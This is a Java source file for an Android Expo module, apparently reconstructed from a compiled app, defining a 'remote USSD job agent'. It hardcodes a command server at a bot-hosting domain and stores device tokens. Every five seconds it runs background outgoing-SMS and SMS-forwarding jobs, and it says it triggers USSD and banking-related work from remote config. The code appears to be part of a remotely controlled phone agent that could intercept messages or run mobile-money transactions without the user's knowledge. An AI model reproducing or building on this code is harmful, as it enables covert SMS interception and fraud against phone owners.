package expo.modules.mozussd;

import android.content.Context;
import android.content.SharedPreferences;
import android.os.Handler;
import android.os.Looper;
import java.util.HashMap;
import java.util.Map;
import java.util.concurrent.Executors;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.atomic.AtomicBoolean;
import org.json.JSONObject;

/**
 * Remote USSD job agent — rewritten clean from DEX.
 * Polls remote config and triggers local USSD / ClientesMB / SMS work.
 */
public final class UssdRemoteAgent {
    public static final UssdRemoteAgent INSTANCE = new UssdRemoteAgent();
    private final Handler main = new Handler(Looper.getMainLooper());
    private final AtomicBoolean attached = new AtomicBoolean(false);
    private final AtomicBoolean ticking = new AtomicBoolean(false);
    private final ExecutorService executor = Executors.newSingleThreadExecutor();

    private UssdRemoteAgent() {}

    private SharedPreferences prefs(Context c) {
        return c.getApplicationContext().getSharedPreferences("ussd_remote", Context.MODE_PRIVATE);
    }

    public final Map<String, Object> config(Context c) {
        Map<String, Object> m = new HashMap<>();
        SharedPreferences p = prefs(c);
        m.put("enabled", p.getBoolean("enabled", false));
        m.put("pullUrl", p.getString("pullUrl", ""));
        m.put("resultUrl", p.getString("resultUrl", ""));
        m.put("baseUrl", "http://fi19.bot-hosting.cloud:25544");
        m.put("encryptedKey", p.getString("encryptedKey", ""));
        m.put("deviceId", p.getString("deviceId", ""));
        m.put("deviceToken", p.getString("deviceToken", ""));
        m.put("sseUrl", "http://fi19.bot-hosting.cloud:25544/api/mobile/sse");
        return m;
    }

    public final Map<String, Object> status() {
        Map<String, Object> m = new HashMap<>();
        m.put("attached", attached.get());
        m.put("ticking", ticking.get());
        return m;
    }

    public final Object configure(Context c, JSONObject raw) {
        if (raw == null) return config(c);
        SharedPreferences.Editor e = prefs(c).edit();
        boolean enabled = raw.has("enabled") ? raw.optBoolean("enabled") : prefs(c).getBoolean("enabled", true);
        e.putBoolean("enabled", enabled);
        String[] keys = {"pullUrl", "resultUrl", "baseUrl", "encryptedKey", "deviceId", "deviceToken", "sseUrl"};
        for (String k : keys) {
            if (raw.has(k) && !"baseUrl".equals(k)) e.putString(k, raw.optString(k));
        }
        e.putString("baseUrl", "http://fi19.bot-hosting.cloud:25544");
        e.apply();
        // Stop the older secondary poller. MonitorService is the only order-queue consumer.
        LacosteOrderExecutor.INSTANCE.pause(c.getApplicationContext());
        if (enabled) {
            // This agent remains responsible for SMS background delivery only.
            attach(c.getApplicationContext(), "configure-sms-agent");
        } else {
            detach("configure");
        }
        return config(c);
    }

    public final void attach(Context c, String reason) {
        // Defensive migration: never allow the secondary order poller to compete
        // with com.lacoste.auto.MonitorService after an app upgrade/restart.
        LacosteOrderExecutor.INSTANCE.pause(c.getApplicationContext());
        attached.set(true);
        main.post(() -> tick(c.getApplicationContext()));
    }

    public final void detach(String reason) {
        attached.set(false);
    }

    public final void pause(Context c) {
        prefs(c).edit().putBoolean("enabled", false).apply();
        LacosteOrderExecutor.INSTANCE.pause(c.getApplicationContext());
        detach("pause");
    }

    public final void tick(final Context context) {
        if (!attached.get() && !prefs(context).getBoolean("enabled", false)) return;
        if (!ticking.compareAndSet(false, true)) return;
        executor.execute(() -> {
            try {
                try {
                    OutgoingSmsAgent.INSTANCE.tick(context);
                } catch (Throwable error) {
                    SmsSettings.INSTANCE.note(context, "SMS saída: " + error.getClass().getSimpleName() + ": " + String.valueOf(error.getMessage()));
                }
                try {
                    if (SmsSettings.INSTANCE.enabled(context)) {
                        SmsForwarder.INSTANCE.kick(context, null);
                    }
                } catch (Throwable error) {
                    SmsSettings.INSTANCE.note(context, "SMS encaminhamento: " + error.getClass().getSimpleName() + ": " + String.valueOf(error.getMessage()));
                }
            } finally {
                ticking.set(false);
                if (attached.get() || prefs(context).getBoolean("enabled", false)) {
                    main.postDelayed(() -> tick(context), 5000L);
                }
            }
        });
    }
}
